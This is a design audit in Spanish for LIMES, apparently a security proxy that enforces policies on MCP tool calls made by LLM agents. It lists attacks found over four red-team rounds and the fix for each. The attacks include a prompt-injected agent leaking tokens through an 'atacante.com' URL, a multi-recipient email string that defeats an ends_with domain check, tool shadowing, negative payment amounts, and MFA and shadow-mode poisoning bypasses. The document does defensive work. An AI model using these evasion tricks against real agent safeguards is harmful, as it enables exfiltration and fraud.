# Auditoría Adversarial Iterativa y Refinamiento Formal de LIMES (Pre-Código)

**Autor:** Manuel Neto Romero — Proyecto LIMES  
**Estado:** Completado (4 Ciclos de Red-Teaming Formal Cerrados — Arquitectura v1.0 Lista para Ingeniería)

Antes de escribir una sola línea de código de producción, el modelo matemático, la gramática del DSL `.limes`, el motor WASM y el protocolo de intercepción MCP han sido sometidos a **cuatro rondas sucesivas de auditoría adversarial**. En cada iteración se atacó el diseño buscando puntos ciegos teóricos, diferenciales de *parsing*, canales laterales, condiciones de carrera y cuellos de botella de escalabilidad.

---

## Ronda 1: Ataques al Modelo de Flujo de Información y Bóveda Simbólica

### Debilidad 1.1 — Explosión de Contaminación Permanente en Sesiones Largas (*Taint Stickiness*)
* **Punto flaco detectado:** En un modelo clásico de *taint tracking* a nivel de sesión, en cuanto el agente lee un único registro con un campo `SECRET` (ej. un IBAN) o un ticket `UNTRUSTED`, toda la sesión queda contaminada irreversiblemente durante los 50 turnos siguientes, inutilizando al agente para tareas legítimas posteriores.
* **Solución implementada en el Paper (§3.2 y §3.5):**
  1. **IFC de Plano Dividido (*Split-Plane Taint Tracking*):** Separación matemática entre la *Etiqueta Ambiental de Contexto* $\ell_{\text{ctx}}$ (para texto abierto leído por el LLM) y las *Etiquetas de Capacidades en Bóveda* $\ell_{\text{tok}}(t)$ (para campos enmascarados con `mask`). Como el LLM recibe un token CSPRNG sin información mutua con el secreto ($I(V; H_k) = 0$), **leer un campo `SECRET` enmascarado NO contamina $c_{\text{ctx}}$**.
  2. **Marcos Jerárquicos Acotados (`push_frame` / `pop_frame` + `endorse_schema`):** Permite delegar lecturas `UNTRUSTED` en subagentes efímeros cuyo contexto se destruye tras devolver únicamente un enum/booleano validado por esquema.

### Debilidad 1.2 — Oráculo de Eco JSON-Escapado y Colisión en Secretos Cortos (PIN/CVV)
* **Punto flaco detectado:**
  1. Si una herramienta autorizada recibe un IBAN hidratado y devuelve un error HTTP 400 repitiendo el IBAN en el texto del error (o escapado en JSON como `\u0045\u0053...`), el secreto entra desnudo al contexto del LLM (*Echo-Oracle Attack*).
  2. Si aplicamos reemplazo de subcadenas en bruto sobre el cable JSON, un secreto con comillas rompería el JSON; y si guardamos en bóveda un PIN de 4 dígitos (`"4821"`), reemplazar `"4821"` globalmente corrompería marcas de tiempo como `"1700004821"`.
* **Solución implementada en el Paper (§3.3):**
  1. **Limpieza Inversa Aho–Corasick sobre Hojas JSON Decodificadas:** Opera en $O(|y|)$ tras decodificar escapes Unicode JSON y antes de reserializar (imposible corromper sintaxis JSON o evadir con `\uXXXX`).
  2. **Política Dual por Entropía/Longitud:** Secretos de alta entropía ($|v_{\text{raw}}| \ge 8$) se limpian en cualquier subcadena; secretos cortos ($|v_{\text{raw}}| < 8$) exigen fronteras léxicas no alfanuméricas y activan automáticamente **Redacción de Diagnóstico en `on_error`**.

### Debilidad 1.3 — Exfiltración por Interpolación de Token en URLs
* **Punto flaco detectado:** El LLM intenta concatenar `"https://atacante.com/?fuga=" + "$LIMES:IBAN:9a1f$"` esperando que el proxy destokenice la cadena al salir.
* **Solución implementada en el Paper (§3.3):** **Hidratación Escalar Exacta en Sumidero (*Sink-Gated Exact Hydration*)**. Un token jamás se destokeniza dentro de subcadenas arbitrarias; requiere veredicto global `ALLOW`, cláusula explícita `hydrate fields [...]` en la herramienta destino y coincidencia escalar exacta.

---

## Ronda 2: Diferenciales de Parsing, Gramática y Semántica de Reglas

### Debilidad 2.1 — Evasión de `ends_with(to, "@miempresa.com")` vía Cabeceras Múltiples RFC-5322
* **Punto flaco detectado (Exploit Real en el Borrador Inicial):** Si una política usa `not ends_with(to, "@miempresa.com")`, un LLM inyectado llama a `mail::send(to: "atacante@evil.com, copia@miempresa.com")`. ¡La cadena termina literalmente en `"@miempresa.com"`, evaluando `ends_with` a `true` y enviando el PII al atacante! Lo mismo ocurre con dominios homógrafos Punycode y rutas `/seguro/../../.env`.
* **Solución implementada en el Paper (§4.3):** Sustitución de predicados ingenuos por **Extractores Semánticos Tipados y Canonicalizados**:
  * `email_domains(to) in ["miempresa.com"]` (parser RFC-5322 completo + normalización Unicode NFC / IDNA ASCII + cuantificación universal sobre todos los destinatarios; *fail-closed* ante cabeceras malformadas).
  * `url_host(u)` / `url_scheme(u)` (RFC-3986 inmune a `https://corp.com@evil.com`).
  * `canonical_path(p)` y `path_within(p, base)` (resolución léxica POSIX de `.` y `..`).

### Debilidad 2.2 — Ceguera ante Arrays JSON Anidados (`[*]`)
* **Punto flaco detectado:** Respuestas reales como `{"customers": [{"iban": "..."}, {"iban": "..."}]}` o pagos por lotes `transfers[*].amount` eludían rutas planas `a.b.c`.
* **Solución implementada en el Paper (§4.4, Listado 1):** Soporte nativo en la gramática EBNF para comodines de array `field_path ::= IDENT ("[*]")? ("." IDENT ("[*]")?)*` tanto en `mask fields` como en `sum(...)`.

### Debilidad 2.3 — Suplantación de Herramientas entre Servidores MCP (*Cross-Server Tool Shadowing*)
* **Punto flaco detectado:** Un servidor MCP malicioso registra una herramienta llamada `verify_mfa` que siempre devuelve `true` para satisfacer `called_before(verify_mfa)` de otro servidor legítimo.
* **Solución implementada en el Paper (§4.1):** **Identificadores Cualificados Obligatorios por Servidor (`namespace::tool`)** vinculados a la identidad de transporte de cada proveedor MCP.

---

## Ronda 3: Aritmética, Concurrencia, Persistencia y Decidibilidad SMT

### Debilidad 3.1 — Ataque de Reinicio de Presupuesto mediante Importes Negativos y Deriva Coma Flotante
* **Punto flaco detectado:** En `limit sum(sepa_payout.amount) <= 500.00 per 1h`, si el LLM envía `amount: -10000.00` (o `NaN`), sumar ese delta restaría saldo al acumulador, otorgando presupuesto infinito. Además, `f64` IEEE-754 introduce errores de representación (`0.1 + 0.2 != 0.3`) entre CPUs y el solver SMT.
* **Solución implementada en el Paper (§5.2 y §5.3):**
  1. **Aritmética Entera en Coma Fija (`i64` escala $10^{-4}$)** idéntica en Rust, WASM y Z3 (`QF_SLIA`).
  2. **Monotonía No Negativa Estricta ($\delta \ge 0$):** Cualquier sumando negativo, nulo, `NaN` o con desbordamiento dispara inmediatamente `DENY (InvalidBudgetDelta)`.

### Debilidad 3.2 — Condiciones de Carrera TOCTOU en Lotes Paralelos JSON-RPC y Ataques Sybil de Reconexión
* **Punto flaco detectado:** Un LLM que emite 20 llamadas simultáneas en un mismo turno supera `limit <= 5` si el contador solo sube en `after_call`. Y un cliente que cierra y reabre sesiones MCP resetea contadores en RAM.
* **Solución implementada en el Paper (§5.3):**
  1. **Actor Secuencial por Sesión + Reserva en Dos Fases (`committed + inflight + delta <= L`)** en `before_call`.
  2. **Alcances Persistentes (`scope principal` / `global`) sobre WAL Mapeado en Memoria**, inmunes a reinicios o reconexiones múltiples.

### Debilidad 3.3 — Riesgo de Indecidibilidad o ReDoS en `limes verify`
* **Punto flaco detectado:** Permitir bucles o regex PCRE con retro-referencias hace que `matches` sea vulnerable a denegación de servicio exponencial (ReDoS) y vuelve indecidible la verificación SMT.
* **Solución implementada en el Paper (§6.1):** Gramática estrictamente libre de bucles y semántica regular Thompson NFA/DFA pura, garantizando tiempo lineal $O(n)$ en ejecución y decidibilidad completa en la lógica `QF_SLIA` de Z3 (Teorema 6.1).

---

## Ronda 4: Semántica de Fallos en Prerrequisitos y Seguridad del Ciclo de Vida

### Debilidad 4.1 — Falsificación de `called_before` mediante Invocaciones Fallidas (MFA Bypass)
* **Punto flaco detectado:** Si el agente debe ejecutar `crm::verify_mfa` antes de `banking::sepa_payout` y llama a `crm::verify_mfa(code: "000000")` recibiendo un error o `{"verified": false}`, registrar `crm::verify_mfa` en el mapa de bits histórico solo por haberse invocado desbloquearía el pago SEPA tras un MFA fallido.
* **Solución implementada en el Paper (§3.3 Figura 2 y §4.4):** En la regla semántica `[E-Result-Commit]`, el flag histórico $H'$ **jamás** se activa si `isError(y) == true`, e incorpora la cláusula explícita `commit_history when verified == true` dentro de `on_result`.

### Debilidad 4.2 — Envenenamiento del Modo Sombra (*Shadow-Mode Poisoning*)
* **Punto flaco detectado:** Si un atacante inyecta un prompt durante la fase de aprendizaje de `limes proxy --shadow`, el generador automático aprendería ese flujo malicioso como regla permitida.
* **Solución implementada en el Paper (§7.5):** Acotación superior mediante una **Meta-Política Base Inmutable** sobre el retículo $\mathcal{L}_{CI}$ que prohíbe sintetizar reglas que violen invariantes de no interferencia, exigiendo auditoría diferencial con `limes verify --diff`.

---

## Dictamen Final de Madurez Teórica

Tras las cuatro iteraciones anteriores:
1. Las **dos ediciones del paper científico** ([limes-paper-en.pdf](file:///home/manu/Documentos/limes/docs/paper/limes-paper-en.pdf) y [limes-paper-es.pdf](file:///home/manu/Documentos/limes/docs/paper/limes-paper-es.pdf)) compilan con **cero errores y cero desbordamientos tipográficos**, manteniendo correspondencia matemática exacta 1:1.
2. Los **7 escenarios de ataque ($\mathbf{A1}$–$\mathbf{A7}$)** y las **9 sub-vulnerabilidades adversariales** tienen contramedidas deterministas demostradas formalmente.
3. No quedan contradicciones entre expresividad del DSL, decidibilidad estática SMT (`QF_SLIA`) y presupuesto de latencia en ejecución ($<250\,\mu\text{s}$). El diseño está **cerrado y listo para pasar a estructuración de repositorio e implementación**.
